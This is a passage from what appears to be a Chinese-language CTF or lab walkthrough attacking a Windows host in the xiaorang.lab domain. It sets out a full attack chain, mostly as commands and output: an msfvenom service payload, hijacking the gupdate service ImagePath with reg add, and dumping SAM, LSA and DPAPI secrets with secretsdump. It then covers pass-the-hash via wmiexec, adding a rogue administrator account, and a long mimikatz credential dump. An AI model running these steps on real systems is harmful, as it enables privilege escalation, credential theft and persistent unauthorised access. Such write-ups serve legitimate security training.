AccessRightType         : System.Security.AccessControl.RegistryRights
AccessRuleType          : System.Security.AccessControl.RegistryAccessRule
AuditRuleType           : System.Security.AccessControl.RegistryAuditRule
AreAccessRulesProtected : True
AreAuditRulesProtected  : False
AreAccessRulesCanonical : True
AreAuditRulesCanonical  : True
​
​
​
PS C:\Users\Adrian> whoami /groups
​
组信息
-----------------
​
组名                                   类型   SID          属性
====================================== ====== ============ ==============================
Everyone                               已知组 S-1-1-0      必需的组, 启用于默认, 启用的组
BUILTIN\Remote Desktop Users           别名   S-1-5-32-555 必需的组, 启用于默认, 启用的组
BUILTIN\Users                          别名   S-1-5-32-545 必需的组, 启用于默认, 启用的组
NT AUTHORITY\REMOTE INTERACTIVE LOGON  已知组 S-1-5-14     必需的组, 启用于默认, 启用的组
NT AUTHORITY\INTERACTIVE               已知组 S-1-5-4      必需的组, 启用于默认, 启用的组
NT AUTHORITY\Authenticated Users       已知组 S-1-5-11     必需的组, 启用于默认, 启用的组
NT AUTHORITY\This Organization         已知组 S-1-5-15     必需的组, 启用于默认, 启用的组
NT AUTHORITY\本地帐户                  已知组 S-1-5-113    必需的组, 启用于默认, 启用的组
LOCAL                                  已知组 S-1-2-0      必需的组, 启用于默认, 启用的组
NT AUTHORITY\NTLM Authentication       已知组 S-1-5-64-10  必需的组, 启用于默认, 启用的组
Mandatory Label\Medium Mandatory Level 标签   S-1-16-8192
```

当前用户也在用户组的，可以进行提权

```
┌──(root㉿kali)-[/home/kali/Desktop]
└─# msfvenom -p windows/x64/exec cmd='C:\windows\system32\cmd.exe /c C:\users\Adrian\Desktop\sam.bat ' --platform windows -f exe-service > a.exe
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 331 bytes
Final size of exe-service file: 48640 bytes
​
reg add "HKLM\SYSTEM\CurrentControlSet\Services\gupdate" /t REG_EXPAND_SZ /v ImagePath /d "C:\Users\Adrian\Desktop\a.exe" /f
```

![](./images/06.webp)

然后将此三个文件复制到kali

```
┌──(root㉿kali)-[/home/kali/Desktop]
└─# impacket-secretsdump LOCAL -sam sam -security security -system system
​
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies
​
[*] Target system bootKey: 0x08092415ee8b9b2ad2f5f5060fb48339
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ba21c629d9fd56aff10c3e826323e6ab:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:44d8d68ed7968b02da0ebddafd2dd43e:::
Adrian:1003:aad3b435b51404eeaad3b435b51404ee:6c625ef79be41377fee7c454184af16a:::
[*] Dumping cached domain logon information (domain/username:hash)
XIAORANG.LAB/Aldrich:$DCC2$10240#Aldrich#e4170181a8bb2a24e6113a9b4895307a: (2022-06-24 03:18:39+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
$MACHINE.ACC:plain_password_hex:146042d4304167a4a765c4455951f2c27f48b18214b07de40eb41e86197800972b6b02be1af9b28d2a6a929f5043e441380365b00014f00a0ec7834ec2197bf825faf01d35eb641c0982b6048a54fa1eefe7846f461af06d03163bb4afb060d50eba898562d2c9df167c3e748f1fbfc1a8aa5c095aeebd42feede2d16ee3517765bc7554c0499cdd1b1bed3c29d2916b2a05f4f4088543ebf1d53344438181f6fe4b180421cdd83ed862c535fc11803e1131820c69c085d397e44f0bd2db08f416f19925ae1a988f3b339f2bca4099533744340c49c069a60057cc850feb33d999b2831fda283f01fc8fa9b0b2d2e844
$MACHINE.ACC: aad3b435b51404eeaad3b435b51404ee:1bf4fe97a793091efc232a7f84d47f3d
[*] DPAPI_SYSTEM
dpapi_machinekey:0x4af114bade59102b7c64e41cde94be2257337fab
dpapi_userkey:0x372392e560b616ecd27b6ec0fe138ef86790b565
[*] NL$KM
 0000   56 4B 21 B3 87 A3 29 41  FD 91 8F 3A 2D 2B 86 CC   VK!...)A...:-+..
 0010   49 4A EE 48 6C CD 9C D7  C7 DA 65 B6 62 4D 35 BD   IJ.Hl.....e.bM5.
 0020   09 F7 59 68 23 69 DE BA  2D 47 84 47 29 AD 5D AE   ..Yh#i..-G.G).].
 0030   A0 5F 19 CA 21 13 E4 6D  01 27 C3 FC 0C C1 0F 2E   ._..!..m.'......
NL$KM:564b21b387a32941fd918f3a2d2b86cc494aee486ccd9cd7c7da65b6624d35bd09f759682369deba2d47844729ad5daea05f19ca2113e46d0127c3fc0cc10f2e
[*] Cleaning up...
```

拿到Admin的hash

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ba21c629d9fd56aff10c3e826323e6ab:::
```

然后就直接打PTH哈希传递

```
proxychains4 impacket-wmiexec administrator@172.22.4.45 -hashes aad3b435b51404eeaad3b435b51404ee:ba21c629d9fd56aff10c3e826323e6ab -codec gbk
​
​
type C:\Users\Administrator\flag\flag02.txt
```

然后我们去新增用户并给予权限

```
net user sun 1@3457q /add
net localgroup administrators sun /add
```

然后直接rdp连接上去

```
​
  .#####.   mimikatz 2.2.0 (x64) #18362 Feb 29 2020 11:13:36
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > http://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > http://pingcastle.com / http://mysmartlogon.com   ***/
​
mimikatz # mimikatz.exe ""privilege::debug"" ""log sekurlsa::logonpasswords full"" exit
ERROR mimikatz_doLocal ; "mimikatz.exe" command of "standard" module not found !
​
Module :        standard
Full name :     Standard module
Description :   Basic commands (does not require module name)
​
            exit  -  Quit mimikatz
             cls  -  Clear screen (doesn't work with redirections, like PsExec)
          answer  -  Answer to the Ultimate Question of Life, the Universe, and Everything
          coffee  -  Please, make me a coffee!
           sleep  -  Sleep an amount of milliseconds
             log  -  Log mimikatz input/output to file
          base64  -  Switch file input/output base64
         version  -  Display some version informations
              cd  -  Change or display current directory
       localtime  -  Displays system local date and time (OJ command)
        hostname  -  Displays system local hostname
​
mimikatz # privilege::debug
Privilege '20' OK
​
mimikatz # log
Using 'mimikatz.log' for logfile : OK
​
mimikatz # sekurlsa::logonpasswords
​
Authentication Id : 0 ; 1925130 (00000000:001d600a)
Session           : RemoteInteractive from 3
User Name         : sun
Domain            : WIN19
Logon Server      : WIN19
Logon Time        : 2025/12/15 20:12:26
SID               : S-1-5-21-3980434786-725135618-2951588801-1004
        msv :
         [00000003] Primary
         * Username : sun
         * Domain   : WIN19
         * NTLM     : 6c625ef79be41377fee7c454184af16a
         * SHA1     : 0df9313e5e3d225cef57c9c895a0c3c21b70c34f
        tspkg :
        wdigest :
         * Username : sun
         * Domain   : WIN19
         * Password : (null)
        kerberos :
         * Username : sun
         * Domain   : WIN19
         * Password : 1@3456q
        ssp :
        credman :
​
Authentication Id : 0 ; 1917102 (00000000:001d40ae)
Session           : Interactive from 3
User Name         : DWM-3
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2025/12/15 20:12:26
SID               : S-1-5-90-0-3
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 5943c35371c96f19bda7b8e67d041727
         * SHA1     : 5a4dc280e89974fdec8cf1b2b76399d26f39b8f8
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 3a 94 de 4d 87 8e 7d 46 88 ec 9c 70 fd f0 c5 3e 4c f3 ce 6a 80 79 46 c6 2f f9 52 9b 4e 1d 90 58 52 2a 4e ac bf 05 09 08 06 0c 4b a9 a2 aa a2 9d db 0d f8 09 82 c0 6e f4 1b 81 93 59 67 54 de 17 82 d7 c3 82 c5 38 13 4f d0 55 98 f6 a2 cc e7 cb 85 84 35 8a 0c 2e 9f d1 90 0c 0f c1 ea 0d d9 c5 d9 7f 29 a3 57 46 6b bf a4 b9 73 9a 80 84 1d df 3f 33 f5 16 e4 ee 2e d3 88 92 cd a5 6e ac e3 eb 71 43 ed 7c b8 a2 9e 52 d5 31 1c 50 9b c8 71 03 e1 8e 4f 60 53 84 13 19 02 e2 8d 92 3f dc 0b 38 2c 13 c1 0e 6b 64 a7 fc 7a 2a a5 0e e0 b0 66 a9 a0 2f 8d 8d 40 f8 72 d3 36 d3 3a a9 0d 3f b9 00 ef 3e 90 d9 36 a2 ad 36 2a 22 cd a0 cc 5b f4 0e a4 6b d3 24 8e 6e 99 59 96 d9 f8 a7 26 09 58 0a c2 3a 69 56 76 40 b9 10 92 a7 5c aa 3d e1 d0 1f
        ssp :
        credman :
​
Authentication Id : 0 ; 1916777 (00000000:001d3f69)
Session           : Interactive from 3
User Name         : DWM-3
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2025/12/15 20:12:26
SID               : S-1-5-90-0-3
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 35333a74f838ed0a6099b82ad68ff06c
         * SHA1     : fd42d46dad31e4e13922ba34277fc63a21d61b68
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 5a 21 6f 6f cf 5f 28 e5 c5 ac 2b 97 99 18 e5 da 1b a7 5a 08 03 c5 2a 6e f3 fe 6c 1a 95 a6 23 7d fd ae c2 fa f6 49 ec 1d 3c ab 56 4d 43 be 0f bb 03 a7 cb d2 73 bb 15 53 b7 ee 53 9b 55 6e c8 fa 21 32 ca 1a 9b b6 5d 47 d6 46 c6 6d b2 12 f2 19 c1 db 6a 05 58 0c fc 25 24 b5 be b0 84 86 27 0e 6a bb 02 22 17 37 a2 a6 a2 09 f7 f2 8a e8 58 d5 9c 48 a9 ff e7 27 8b 88 16 bb 95 44 e0 dd 24 c1 ba 2e 8d 85 00 7b 81 46 4e 2e e8 6c 72 46 88 fb cc 49 ab 8a 3f fa 5d bf e0 ad 02 2d 9f 78 1c cb 2f e3 32 7a 4c 2e c7 41 6e 3b 5c 39 08 c8 ce 31 19 6c c8 82 15 5d 20 bb b6 63 6a 7a 68 d7 75 2a ba 20 19 b5 05 ed b5 fa 32 30 88 fa 7a 6d 02 18 ab 22 9e db 9c cc 79 80 47 04 2f 40 c2 82 99 07 eb 7f 27 02 dc 22 20 44 d0 5b 39 48 2c 80 99 ef
        ssp :
        credman :
​
Authentication Id : 0 ; 779539 (00000000:000be513)
Session           : Interactive from 2
User Name         : DWM-2
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2025/12/15 20:06:38
SID               : S-1-5-90-0-2
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 5943c35371c96f19bda7b8e67d041727
         * SHA1     : 5a4dc280e89974fdec8cf1b2b76399d26f39b8f8
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 3a 94 de 4d 87 8e 7d 46 88 ec 9c 70 fd f0 c5 3e 4c f3 ce 6a 80 79 46 c6 2f f9 52 9b 4e 1d 90 58 52 2a 4e ac bf 05 09 08 06 0c 4b a9 a2 aa a2 9d db 0d f8 09 82 c0 6e f4 1b 81 93 59 67 54 de 17 82 d7 c3 82 c5 38 13 4f d0 55 98 f6 a2 cc e7 cb 85 84 35 8a 0c 2e 9f d1 90 0c 0f c1 ea 0d d9 c5 d9 7f 29 a3 57 46 6b bf a4 b9 73 9a 80 84 1d df 3f 33 f5 16 e4 ee 2e d3 88 92 cd a5 6e ac e3 eb 71 43 ed 7c b8 a2 9e 52 d5 31 1c 50 9b c8 71 03 e1 8e 4f 60 53 84 13 19 02 e2 8d 92 3f dc 0b 38 2c 13 c1 0e 6b 64 a7 fc 7a 2a a5 0e e0 b0 66 a9 a0 2f 8d 8d 40 f8 72 d3 36 d3 3a a9 0d 3f b9 00 ef 3e 90 d9 36 a2 ad 36 2a 22 cd a0 cc 5b f4 0e a4 6b d3 24 8e 6e 99 59 96 d9 f8 a7 26 09 58 0a c2 3a 69 56 76 40 b9 10 92 a7 5c aa 3d e1 d0 1f
        ssp :
        credman :
​
Authentication Id : 0 ; 778298 (00000000:000be03a)
Session           : Interactive from 2
User Name         : UMFD-2
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 2025/12/15 20:06:38
SID               : S-1-5-96-0-2
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 35333a74f838ed0a6099b82ad68ff06c
         * SHA1     : fd42d46dad31e4e13922ba34277fc63a21d61b68
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 5a 21 6f 6f cf 5f 28 e5 c5 ac 2b 97 99 18 e5 da 1b a7 5a 08 03 c5 2a 6e f3 fe 6c 1a 95 a6 23 7d fd ae c2 fa f6 49 ec 1d 3c ab 56 4d 43 be 0f bb 03 a7 cb d2 73 bb 15 53 b7 ee 53 9b 55 6e c8 fa 21 32 ca 1a 9b b6 5d 47 d6 46 c6 6d b2 12 f2 19 c1 db 6a 05 58 0c fc 25 24 b5 be b0 84 86 27 0e 6a bb 02 22 17 37 a2 a6 a2 09 f7 f2 8a e8 58 d5 9c 48 a9 ff e7 27 8b 88 16 bb 95 44 e0 dd 24 c1 ba 2e 8d 85 00 7b 81 46 4e 2e e8 6c 72 46 88 fb cc 49 ab 8a 3f fa 5d bf e0 ad 02 2d 9f 78 1c cb 2f e3 32 7a 4c 2e c7 41 6e 3b 5c 39 08 c8 ce 31 19 6c c8 82 15 5d 20 bb b6 63 6a 7a 68 d7 75 2a ba 20 19 b5 05 ed b5 fa 32 30 88 fa 7a 6d 02 18 ab 22 9e db 9c cc 79 80 47 04 2f 40 c2 82 99 07 eb 7f 27 02 dc 22 20 44 d0 5b 39 48 2c 80 99 ef
        ssp :
        credman :
​
Authentication Id : 0 ; 996 (00000000:000003e4)
Session           : Service from 0
User Name         : WIN19$
Domain            : XIAORANG
Logon Server      : (null)
Logon Time        : 2025/12/15 20:01:20
SID               : S-1-5-20
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 35333a74f838ed0a6099b82ad68ff06c
         * SHA1     : fd42d46dad31e4e13922ba34277fc63a21d61b68
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : win19$
         * Domain   : XIAORANG.LAB
         * Password : 5a 21 6f 6f cf 5f 28 e5 c5 ac 2b 97 99 18 e5 da 1b a7 5a 08 03 c5 2a 6e f3 fe 6c 1a 95 a6 23 7d fd ae c2 fa f6 49 ec 1d 3c ab 56 4d 43 be 0f bb 03 a7 cb d2 73 bb 15 53 b7 ee 53 9b 55 6e c8 fa 21 32 ca 1a 9b b6 5d 47 d6 46 c6 6d b2 12 f2 19 c1 db 6a 05 58 0c fc 25 24 b5 be b0 84 86 27 0e 6a bb 02 22 17 37 a2 a6 a2 09 f7 f2 8a e8 58 d5 9c 48 a9 ff e7 27 8b 88 16 bb 95 44 e0 dd 24 c1 ba 2e 8d 85 00 7b 81 46 4e 2e e8 6c 72 46 88 fb cc 49 ab 8a 3f fa 5d bf e0 ad 02 2d 9f 78 1c cb 2f e3 32 7a 4c 2e c7 41 6e 3b 5c 39 08 c8 ce 31 19 6c c8 82 15 5d 20 bb b6 63 6a 7a 68 d7 75 2a ba 20 19 b5 05 ed b5 fa 32 30 88 fa 7a 6d 02 18 ab 22 9e db 9c cc 79 80 47 04 2f 40 c2 82 99 07 eb 7f 27 02 dc 22 20 44 d0 5b 39 48 2c 80 99 ef
        ssp :
        credman :
​
Authentication Id : 0 ; 26930 (00000000:00006932)
Session           : UndefinedLogonType from 0
User Name         : (null)
Domain            : (null)
Logon Server      : (null)
Logon Time        : 2025/12/15 20:01:19
SID               :
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 35333a74f838ed0a6099b82ad68ff06c
         * SHA1     : fd42d46dad31e4e13922ba34277fc63a21d61b68
        tspkg :
        wdigest :
        kerberos :
        ssp :
        credman :
​
Authentication Id : 0 ; 1925159 (00000000:001d6027)
Session           : RemoteInteractive from 3
User Name         : sun
Domain            : WIN19
Logon Server      : WIN19
Logon Time        : 2025/12/15 20:12:26
SID               : S-1-5-21-3980434786-725135618-2951588801-1004
        msv :
         [00000003] Primary
         * Username : sun
         * Domain   : WIN19
         * NTLM     : 6c625ef79be41377fee7c454184af16a
         * SHA1     : 0df9313e5e3d225cef57c9c895a0c3c21b70c34f
        tspkg :
        wdigest :
         * Username : sun
         * Domain   : WIN19
         * Password : (null)
        kerberos :
         * Username : sun
         * Domain   : WIN19
         * Password : (null)
        ssp :
        credman :
​
Authentication Id : 0 ; 1915242 (00000000:001d396a)
Session           : Interactive from 3
User Name         : UMFD-3
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 2025/12/15 20:12:25
SID               : S-1-5-96-0-3
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 35333a74f838ed0a6099b82ad68ff06c
         * SHA1     : fd42d46dad31e4e13922ba34277fc63a21d61b68
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 5a 21 6f 6f cf 5f 28 e5 c5 ac 2b 97 99 18 e5 da 1b a7 5a 08 03 c5 2a 6e f3 fe 6c 1a 95 a6 23 7d fd ae c2 fa f6 49 ec 1d 3c ab 56 4d 43 be 0f bb 03 a7 cb d2 73 bb 15 53 b7 ee 53 9b 55 6e c8 fa 21 32 ca 1a 9b b6 5d 47 d6 46 c6 6d b2 12 f2 19 c1 db 6a 05 58 0c fc 25 24 b5 be b0 84 86 27 0e 6a bb 02 22 17 37 a2 a6 a2 09 f7 f2 8a e8 58 d5 9c 48 a9 ff e7 27 8b 88 16 bb 95 44 e0 dd 24 c1 ba 2e 8d 85 00 7b 81 46 4e 2e e8 6c 72 46 88 fb cc 49 ab 8a 3f fa 5d bf e0 ad 02 2d 9f 78 1c cb 2f e3 32 7a 4c 2e c7 41 6e 3b 5c 39 08 c8 ce 31 19 6c c8 82 15 5d 20 bb b6 63 6a 7a 68 d7 75 2a ba 20 19 b5 05 ed b5 fa 32 30 88 fa 7a 6d 02 18 ab 22 9e db 9c cc 79 80 47 04 2f 40 c2 82 99 07 eb 7f 27 02 dc 22 20 44 d0 5b 39 48 2c 80 99 ef
        ssp :
        credman :
​
Authentication Id : 0 ; 855904 (00000000:000d0f60)
Session           : RemoteInteractive from 2
User Name         : Adrian
Domain            : WIN19
Logon Server      : WIN19
Logon Time        : 2025/12/15 20:07:20
SID               : S-1-5-21-3980434786-725135618-2951588801-1003
        msv :
         [00000003] Primary
         * Username : Adrian
         * Domain   : WIN19
         * NTLM     : 11c2f527eaa3de7380f03a2ee66e6665
         * SHA1     : 6eb1a2584f96dfb0d8eee700d9427ea64d5e63c2
        tspkg :
        wdigest :
         * Username : Adrian
         * Domain   : WIN19
         * Password : (null)
        kerberos :
         * Username : Adrian
         * Domain   : WIN19
         * Password : (null)
        ssp :
        credman :
​
Authentication Id : 0 ; 778921 (00000000:000be2a9)
Session           : Interactive from 2
User Name         : DWM-2
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2025/12/15 20:06:38
SID               : S-1-5-90-0-2
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 35333a74f838ed0a6099b82ad68ff06c
         * SHA1     : fd42d46dad31e4e13922ba34277fc63a21d61b68
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 5a 21 6f 6f cf 5f 28 e5 c5 ac 2b 97 99 18 e5 da 1b a7 5a 08 03 c5 2a 6e f3 fe 6c 1a 95 a6 23 7d fd ae c2 fa f6 49 ec 1d 3c ab 56 4d 43 be 0f bb 03 a7 cb d2 73 bb 15 53 b7 ee 53 9b 55 6e c8 fa 21 32 ca 1a 9b b6 5d 47 d6 46 c6 6d b2 12 f2 19 c1 db 6a 05 58 0c fc 25 24 b5 be b0 84 86 27 0e 6a bb 02 22 17 37 a2 a6 a2 09 f7 f2 8a e8 58 d5 9c 48 a9 ff e7 27 8b 88 16 bb 95 44 e0 dd 24 c1 ba 2e 8d 85 00 7b 81 46 4e 2e e8 6c 72 46 88 fb cc 49 ab 8a 3f fa 5d bf e0 ad 02 2d 9f 78 1c cb 2f e3 32 7a 4c 2e c7 41 6e 3b 5c 39 08 c8 ce 31 19 6c c8 82 15 5d 20 bb b6 63 6a 7a 68 d7 75 2a ba 20 19 b5 05 ed b5 fa 32 30 88 fa 7a 6d 02 18 ab 22 9e db 9c cc 79 80 47 04 2f 40 c2 82 99 07 eb 7f 27 02 dc 22 20 44 d0 5b 39 48 2c 80 99 ef
        ssp :
        credman :
​
Authentication Id : 0 ; 995 (00000000:000003e3)
Session           : Service from 0
User Name         : IUSR
Domain            : NT AUTHORITY
Logon Server      : (null)
Logon Time        : 2025/12/15 20:01:23
SID               : S-1-5-17
        msv :
        tspkg :
        wdigest :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        kerberos :
        ssp :
        credman :
​
Authentication Id : 0 ; 997 (00000000:000003e5)
Session           : Service from 0
User Name         : LOCAL SERVICE
Domain            : NT AUTHORITY
Logon Server      : (null)
Logon Time        : 2025/12/15 20:01:20
SID               : S-1-5-19
        msv :
        tspkg :
        wdigest :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        kerberos :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        ssp :
        credman :
​
Authentication Id : 0 ; 57474 (00000000:0000e082)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2025/12/15 20:01:20
SID               : S-1-5-90-0-1
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 5943c35371c96f19bda7b8e67d041727
         * SHA1     : 5a4dc280e89974fdec8cf1b2b76399d26f39b8f8
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 3a 94 de 4d 87 8e 7d 46 88 ec 9c 70 fd f0 c5 3e 4c f3 ce 6a 80 79 46 c6 2f f9 52 9b 4e 1d 90 58 52 2a 4e ac bf 05 09 08 06 0c 4b a9 a2 aa a2 9d db 0d f8 09 82 c0 6e f4 1b 81 93 59 67 54 de 17 82 d7 c3 82 c5 38 13 4f d0 55 98 f6 a2 cc e7 cb 85 84 35 8a 0c 2e 9f d1 90 0c 0f c1 ea 0d d9 c5 d9 7f 29 a3 57 46 6b bf a4 b9 73 9a 80 84 1d df 3f 33 f5 16 e4 ee 2e d3 88 92 cd a5 6e ac e3 eb 71 43 ed 7c b8 a2 9e 52 d5 31 1c 50 9b c8 71 03 e1 8e 4f 60 53 84 13 19 02 e2 8d 92 3f dc 0b 38 2c 13 c1 0e 6b 64 a7 fc 7a 2a a5 0e e0 b0 66 a9 a0 2f 8d 8d 40 f8 72 d3 36 d3 3a a9 0d 3f b9 00 ef 3e 90 d9 36 a2 ad 36 2a 22 cd a0 cc 5b f4 0e a4 6b d3 24 8e 6e 99 59 96 d9 f8 a7 26 09 58 0a c2 3a 69 56 76 40 b9 10 92 a7 5c aa 3d e1 d0 1f
        ssp :
        credman :
​
Authentication Id : 0 ; 57456 (00000000:0000e070)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2025/12/15 20:01:20
SID               : S-1-5-90-0-1
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 35333a74f838ed0a6099b82ad68ff06c
         * SHA1     : fd42d46dad31e4e13922ba34277fc63a21d61b68
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 5a 21 6f 6f cf 5f 28 e5 c5 ac 2b 97 99 18 e5 da 1b a7 5a 08 03 c5 2a 6e f3 fe 6c 1a 95 a6 23 7d fd ae c2 fa f6 49 ec 1d 3c ab 56 4d 43 be 0f bb 03 a7 cb d2 73 bb 15 53 b7 ee 53 9b 55 6e c8 fa 21 32 ca 1a 9b b6 5d 47 d6 46 c6 6d b2 12 f2 19 c1 db 6a 05 58 0c fc 25 24 b5 be b0 84 86 27 0e 6a bb 02 22 17 37 a2 a6 a2 09 f7 f2 8a e8 58 d5 9c 48 a9 ff e7 27 8b 88 16 bb 95 44 e0 dd 24 c1 ba 2e 8d 85 00 7b 81 46 4e 2e e8 6c 72 46 88 fb cc 49 ab 8a 3f fa 5d bf e0 ad 02 2d 9f 78 1c cb 2f e3 32 7a 4c 2e c7 41 6e 3b 5c 39 08 c8 ce 31 19 6c c8 82 15 5d 20 bb b6 63 6a 7a 68 d7 75 2a ba 20 19 b5 05 ed b5 fa 32 30 88 fa 7a 6d 02 18 ab 22 9e db 9c cc 79 80 47 04 2f 40 c2 82 99 07 eb 7f 27 02 dc 22 20 44 d0 5b 39 48 2c 80 99 ef
        ssp :
        credman :
​
Authentication Id : 0 ; 28107 (00000000:00006dcb)
Session           : Interactive from 1
User Name         : UMFD-1
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 2025/12/15 20:01:20
SID               : S-1-5-96-0-1
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 35333a74f838ed0a6099b82ad68ff06c
         * SHA1     : fd42d46dad31e4e13922ba34277fc63a21d61b68
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 5a 21 6f 6f cf 5f 28 e5 c5 ac 2b 97 99 18 e5 da 1b a7 5a 08 03 c5 2a 6e f3 fe 6c 1a 95 a6 23 7d fd ae c2 fa f6 49 ec 1d 3c ab 56 4d 43 be 0f bb 03 a7 cb d2 73 bb 15 53 b7 ee 53 9b 55 6e c8 fa 21 32 ca 1a 9b b6 5d 47 d6 46 c6 6d b2 12 f2 19 c1 db 6a 05 58 0c fc 25 24 b5 be b0 84 86 27 0e 6a bb 02 22 17 37 a2 a6 a2 09 f7 f2 8a e8 58 d5 9c 48 a9 ff e7 27 8b 88 16 bb 95 44 e0 dd 24 c1 ba 2e 8d 85 00 7b 81 46 4e 2e e8 6c 72 46 88 fb cc 49 ab 8a 3f fa 5d bf e0 ad 02 2d 9f 78 1c cb 2f e3 32 7a 4c 2e c7 41 6e 3b 5c 39 08 c8 ce 31 19 6c c8 82 15 5d 20 bb b6 63 6a 7a 68 d7 75 2a ba 20 19 b5 05 ed b5 fa 32 30 88 fa 7a 6d 02 18 ab 22 9e db 9c cc 79 80 47 04 2f 40 c2 82 99 07 eb 7f 27 02 dc 22 20 44 d0 5b 39 48 2c 80 99 ef
        ssp :
        credman :
​
Authentication Id : 0 ; 28077 (00000000:00006dad)
Session           : Interactive from 0
User Name         : UMFD-0
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 2025/12/15 20:01:20
SID               : S-1-5-96-0-0
        msv :
         [00000003] Primary
         * Username : WIN19$
         * Domain   : XIAORANG
         * NTLM     : 35333a74f838ed0a6099b82ad68ff06c
         * SHA1     : fd42d46dad31e4e13922ba34277fc63a21d61b68
        tspkg :
        wdigest :
         * Username : WIN19$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : WIN19$
         * Domain   : xiaorang.lab
         * Password : 5a 21 6f 6f cf 5f 28 e5 c5 ac 2b 97 99 18 e5 da 1b a7 5a 08 03 c5 2a 6e f3 fe 6c 1a 95 a6 23 7d fd ae c2 fa f6 49 ec 1d 3c ab 56 4d 43 be 0f bb 03 a7 cb d2 73 bb 15 53 b7 ee 53 9b 55 6e c8 fa 21 32 ca 1a 9b b6 5d 47 d6 46 c6 6d b2 12 f2 19 c1 db 6a 05 58 0c fc 25 24 b5 be b0 84 86 27 0e 6a bb 02 22 17 37 a2 a6 a2 09 f7 f2 8a e8 58 d5 9c 48 a9 ff e7 27 8b 88 16 bb 95 44 e0 dd 24 c1 ba 2e 8d 85 00 7b 81 46 4e 2e e8 6c 72 46 88 fb cc 49 ab 8a 3f fa 5d bf e0 ad 02 2d 9f 78 1c cb 2f e3 32 7a 4c 2e c7 41 6e 3b 5c 39 08 c8 ce 31 19 6c c8 82 15 5d 20 bb b6 63 6a 7a 68 d7 75 2a ba 20 19 b5 05 ed b5 fa 32 30 88 fa 7a 6d 02 18 ab 22 9e db 9c cc 79 80 47 04 2f 40 c2 82 99 07 eb 7f 27 02 dc 22 20 44 d0 5b 39 48 2c 80 99 ef
        ssp :
        credman :
​
Authentication Id : 0 ; 999 (00000000:000003e7)
Session           : UndefinedLogonType from 0
User Name         : WIN19$
Domain            : XIAORANG
Logon Server      : (null)
Logon Time        : 2025/12/15 20:01:19
SID               : S-1-5-18
        msv :
        tspkg :
        wdigest :
